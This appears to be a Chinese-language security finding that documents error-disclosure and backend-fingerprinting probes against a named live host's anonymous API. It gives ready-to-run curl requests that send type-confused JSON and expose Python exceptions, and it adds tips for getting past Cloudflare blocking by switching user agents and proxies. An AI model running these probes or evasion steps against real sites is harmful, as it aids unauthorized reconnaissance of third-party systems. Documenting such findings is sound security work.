# 自研 Python http.server 后台匿名接口类型混淆触发未捕获异常并回显内部错误

## 结论
cdk.laogou.org 为自研 Python http.server 后台（GPT 自助取号 / 卡密兑换 CDK 后台）。匿名接口 `POST /api/redeem`（参数 count）与 `POST /api/export`（参数 claimTokens）对输入做类型转换/迭代时**无类型校验、无 try/except 兜底**，异常原文经 JSON `detail` 字段回显：

- `count=[1]` → `float() argument must be a string or a real number, not 'list'`（TypeError）
- `count="abc"` → `could not convert string to float: 'abc'`（ValueError）
- `count={"a":1}` → `... not 'dict'`
- `claimTokens=12345` → `'int' object is not iterable`（TypeError）

不支持的方法（PUT 等）返回 BaseHTTPRequestHandler 默认 501 页 `Error code: 501 / Message: Unsupported method ('PUT').`；`GET /api/health` 返回 `{"ok":true,"storage":"mysql",...}`。

综合判定：后端为**自研 Python http.server + MySQL**，匿名即可确认，且暴露了内部类型转换细节（`float()` 强转、`for ... in claimTokens` 迭代）与异常兜底缺失。属 improper-error-handling / 后端指纹泄露，严重度 low，不构成数据读取或权限提升。

> 与 kb#719 的关系：719 是同一主机的**鉴权门** oracle（`x-admin-secret` 非 ASCII → `hmac.compare_digest` TypeError → 502）；本条是**匿名业务接口**的类型混淆异常回显（500 + detail），触发点、代码路径、端点均不同，独立成条。

## 复现步骤（照着可复现）
前置：无需任何凭据，匿名可达（经 Cloudflare 前门）；`requestId` 需为至少约 8 位的有效格式字符串。建议 `-sk`、≥2s/请求控速。

1. 基线（证明端点存在、标量参数走正常分支、无异常）：
```bash
curl -sk -i -X POST "https://cdk.laogou.org/api/redeem" -H "Content-Type: application/json" \
  --data '{"cardKey":"AAAAAAAA-BBBB-CCCC-DDDD","count":1,"requestId":"abcdef0123456789"}'
# 期望：HTTP 404 {"ok":false,"detail":"兑换凭证不存在或未开通：第 1 张","shared":{...}}
```

2. 触发 TypeError（count 传数组，未被类型校验拦截，float(list) 抛异常未捕获）：
```bash
curl -sk -i -X POST "https://cdk.laogou.org/api/redeem" -H "Content-Type: application/json" \
  --data '{"cardKey":"AAAAAAAA-BBBB","count":[1],"requestId":"abcdef0123457007"}'
# 期望：HTTP 500 {"ok":false,"detail":"float() argument must be a string or a real number, not 'list'"}
```

3. 触发 ValueError（同类未捕获异常，可复现并回显内部转换细节）：
```bash
curl -sk -i -X POST "https://cdk.laogou.org/api/redeem" -H "Content-Type: application/json" \
  --data '{"cardKey":"AAAAAAAA-BBBB","count":"abc","requestId":"abcdef0123458001"}'
# 期望：HTTP 500 {"ok":false,"detail":"could not convert string to float: 'abc'"}
# 变体：count={"a":1} → "...not 'dict'"
```

4. 第二接口同样缺类型校验（claimTokens 传整数 → 迭代 int 报错）：
```bash
curl -sk -i -X POST "https://cdk.laogou.org/api/export" -H "Content-Type: application/json" \
  --data '{"claimTokens":12345,"format":"cpa_json"}'
# 期望：HTTP 500 {"ok":false,"detail":"'int' object is not iterable"}
```

5. 指纹佐证（默认 Python BaseHTTPRequestHandler 错误页，定后端框架）：
```bash
curl -sk -i -X PUT "https://cdk.laogou.org/api/redeem" --data 'x'
# 期望：HTTP 501 text/html: "Error code: 501 / Message: Unsupported method ('PUT')."
```

6. 存储指纹：
```bash
curl -sk -i "https://cdk.laogou.org/api/health"
# 期望：HTTP 200 {"ok":true,"storage":"mysql",...}
```

## 判据
- 标量参数 404（业务分支）、数组/字符串/对象参数 500 且 `detail` 含 Python 异常原文 ⇒ 无类型校验 + 无异常兜底。
- 501 页为 BaseHTTPRequestHandler 默认格式 + health 返回 `storage:mysql` ⇒ 后端为自研 Python http.server + MySQL。

## 失败常见原因
1. 后端已加 try/except 或统一 500 兜底 → 异常原文不再回显，指纹泄露面收窄；
2. Cloudflare 拦截/风控（403/429/验证码）→ 降频、换 UA、走代理出口重试；
3. `requestId` 格式不合规（过短/非法字符）→ 本地参数校验先拦截，需用 ≥8 位有效字符串。